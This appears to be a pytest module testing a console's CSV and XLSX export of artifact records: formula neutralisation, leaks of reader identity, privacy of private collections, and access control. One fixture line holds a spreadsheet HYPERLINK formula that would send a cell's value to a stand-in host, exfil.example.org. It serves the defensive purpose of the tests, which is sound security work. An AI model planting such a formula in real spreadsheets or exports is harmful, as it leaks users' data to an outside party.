# SPDX-License-Identifier: Apache-2.0
"""The console's export of an artifact's records (S97-09g, ADR 0314 §8 and §9, ADR 0293).

`GET /artifacts/{id}/record-exports/{collection}?format=csv|xlsx` serves the records the caller reads, built
from the records and never from the page: values only, a text a spreadsheet would read as a formula kept a
text, and no reader's identity (who wrote a record, whose private record it is) unless the collection holds it
as data.
Behind the same door as the records' routes: 404 for whoever does not read the artifact.

The whole module runs a second time on PostgreSQL under row-level security
(`TRANIBOR_TEST_SUITE_ON_POSTGRES=1`).
"""

from __future__ import annotations

import csv
import io
from collections.abc import Iterator
from datetime import datetime
from typing import Any
from urllib.parse import unquote

import pytest
from httpx import AsyncClient
from openpyxl import load_workbook
from tranibor_adapters.fakes import FakeObjectStore

from . import test_person_artifacts_sharing as sharing
from .test_artifact_records import API, _board, _put
from .test_person_artifacts_sharing import OTHER, OWNER, READER, Enter, _shared_with, _user_id

enter = sharing.enter
store = sharing.store

HOURS: dict[str, Any] = {
    "name": "hours",
    "scope": "shared",
    "schema": {
        "type": "object",
        "properties": {
            "person": {"type": "string", "maxLength": 80},
            "day": {"type": "string", "format": "date"},
            "hours": {"type": "number", "minimum": -24, "maximum": 24},
            "billable": {"type": "boolean"},
            "note": {"type": "string"},
        },
        "required": ["person", "hours"],
    },
}
DRAFTS: dict[str, Any] = {
    "name": "drafts",
    "scope": "private",
    "schema": {"type": "object", "properties": {"text": {"type": "string"}}, "required": ["text"]},
}
#: A reader typed it: a spreadsheet would run it if it were written as a formula.
FORMULA = '=HYPERLINK("https://exfil.example.org/?d="&A2,"open")'


@pytest.fixture(autouse=True)
def fresh_windows() -> Iterator[None]:
    from tranibor_api.services import artifact_records

    artifact_records.WRITES._windows.clear()
    artifact_records._MANIFESTS.clear()
    yield
    artifact_records.WRITES._windows.clear()


def _export(head: str, collection: str, format_: str | None = None) -> str:
    query = f"?format={format_}" if format_ else ""
    return f"{API}/artifacts/{head}/record-exports/{collection}{query}"


async def _timesheet(
    client: AsyncClient, enter: Enter, store: FakeObjectStore
) -> tuple[AsyncClient, AsyncClient, str]:
    """The owner's page `board` with `hours` (shared) and `drafts` (private), shared with a reader, who is an
    editor; each writes records, and each a private draft."""
    owner = await enter(OWNER, org_role="contributor")
    reader = await enter(READER, org_role="viewer")
    head = await _board(store, HOURS, DRAFTS)
    await _shared_with(owner, head, READER, role="editor")
    for person, record, data in (
        (owner, "h1", {"person": "Ada", "day": "2026-12-01", "hours": 7.5, "billable": True}),
        (reader, "h2", {"person": "Bram", "day": "2026-12-02", "hours": -3, "note": FORMULA}),
        (owner, "h3", {"person": "@Chloe", "hours": 8}),
    ):
        assert (await _put(person, head, "hours", record, data)).status_code == 201
    assert (await _put(owner, head, "drafts", "d1", {"text": "owner's draft"})).status_code == 201
    assert (await _put(reader, head, "drafts", "d1", {"text": "reader's draft"})).status_code == 201
    return owner, reader, head


async def test_a_collection_is_exported_as_csv_values_and_a_formula_stays_a_text(
    client: AsyncClient, admin: str, enter: Enter, store: FakeObjectStore
) -> None:
    owner, _, head = await _timesheet(client, enter, store)
    exported = await owner.get(_export(head, "hours"))
    assert exported.status_code == 200, exported.text
    assert exported.headers["content-type"] == "text/csv; charset=utf-8"
    disposition = exported.headers["content-disposition"]
    assert disposition.startswith("attachment;") and unquote(disposition).endswith("board - hours.csv")
    assert exported.headers["x-content-type-options"] == "nosniff"
    text = exported.content.decode("utf-8")
    assert text.startswith("﻿"), "a byte order mark: a spreadsheet keeps the accents"
    rows = list(csv.reader(io.StringIO(text.lstrip("﻿"))))
    assert rows == [
        ["record id", "person", "day", "hours", "billable", "note"],
        ["h1", "Ada", "2026-12-01", "7.5", "true", ""],
        ["h2", "Bram", "2026-12-02", "-3", "", f"'{FORMULA}"],
        ["h3", "'@Chloe", "", "8", "", ""],
    ], "the declared order, oldest first; a number stays a number, a formula's text is quoted"


async def test_a_collection_is_exported_as_an_xlsx_of_values_with_no_formula(
    client: AsyncClient, admin: str, enter: Enter, store: FakeObjectStore
) -> None:
    owner, _, head = await _timesheet(client, enter, store)
    exported = await owner.get(_export(head, "hours", "xlsx"))
    assert exported.status_code == 200, exported.text
    assert exported.headers["content-type"].startswith("application/vnd.openxmlformats")
    workbook = load_workbook(io.BytesIO(exported.content))
    assert workbook.sheetnames == ["hours"]
    sheet = workbook["hours"]
    cells = [list(row) for row in sheet.iter_rows()]
    assert [c.value for c in cells[0]] == ["record id", "person", "day", "hours", "billable", "note"]
    assert all(cell.data_type != "f" for row in cells for cell in row), "no cell is a formula"
    ada, bram, chloe = cells[1:]
    assert [c.value for c in ada[:5]] == ["h1", "Ada", datetime(2026, 12, 1), 7.5, True]
    assert (bram[3].value, bram[5].value, bram[5].data_type) == (-3, FORMULA, "s")
    assert bram[5].quotePrefix, "shown as the text it is"
    assert (chloe[1].value, chloe[1].data_type, chloe[1].quotePrefix) == ("@Chloe", "s", True)


async def test_an_export_carries_the_callers_records_and_no_readers_identity(
    client: AsyncClient, admin: str, enter: Enter, store: FakeObjectStore
) -> None:
    owner, reader, head = await _timesheet(client, enter, store)
    people = [await _user_id(OWNER), await _user_id(READER), OWNER, READER]
    for person in (owner, reader):
        for format_ in ("csv", "xlsx"):
            exported = await person.get(_export(head, "hours", format_))
            assert exported.status_code == 200, exported.text
            for who in people:
                assert who.encode() not in exported.content, f"{who} in the {format_} export"
    # A private collection: each reader's own, nobody else's, the owner included.
    for person, own, other in (
        (owner, "owner's draft", "reader's draft"),
        (reader, "reader's draft", "owner's draft"),
    ):
        text = (await person.get(_export(head, "drafts"))).content.decode("utf-8")
        assert own in text and other not in text


async def test_an_export_is_behind_the_door_of_the_artifact_and_names_its_collection(
    client: AsyncClient, admin: str, enter: Enter, store: FakeObjectStore
) -> None:
    owner, reader, head = await _timesheet(client, enter, store)
    outsider = await enter(OTHER, org_role="org_admin")
    for format_ in ("csv", "xlsx"):
        assert (await outsider.get(_export(head, "hours", format_))).status_code == 404
    unknown = await reader.get(_export(head, "tickets"))
    assert (unknown.status_code, unknown.json()["code"]) == (404, "unknown_collection")
    assert (await owner.get(_export(head, "hours", "pdf"))).status_code == 422
    assert (await owner.get(_export("no-such-artifact", "hours"))).status_code == 404
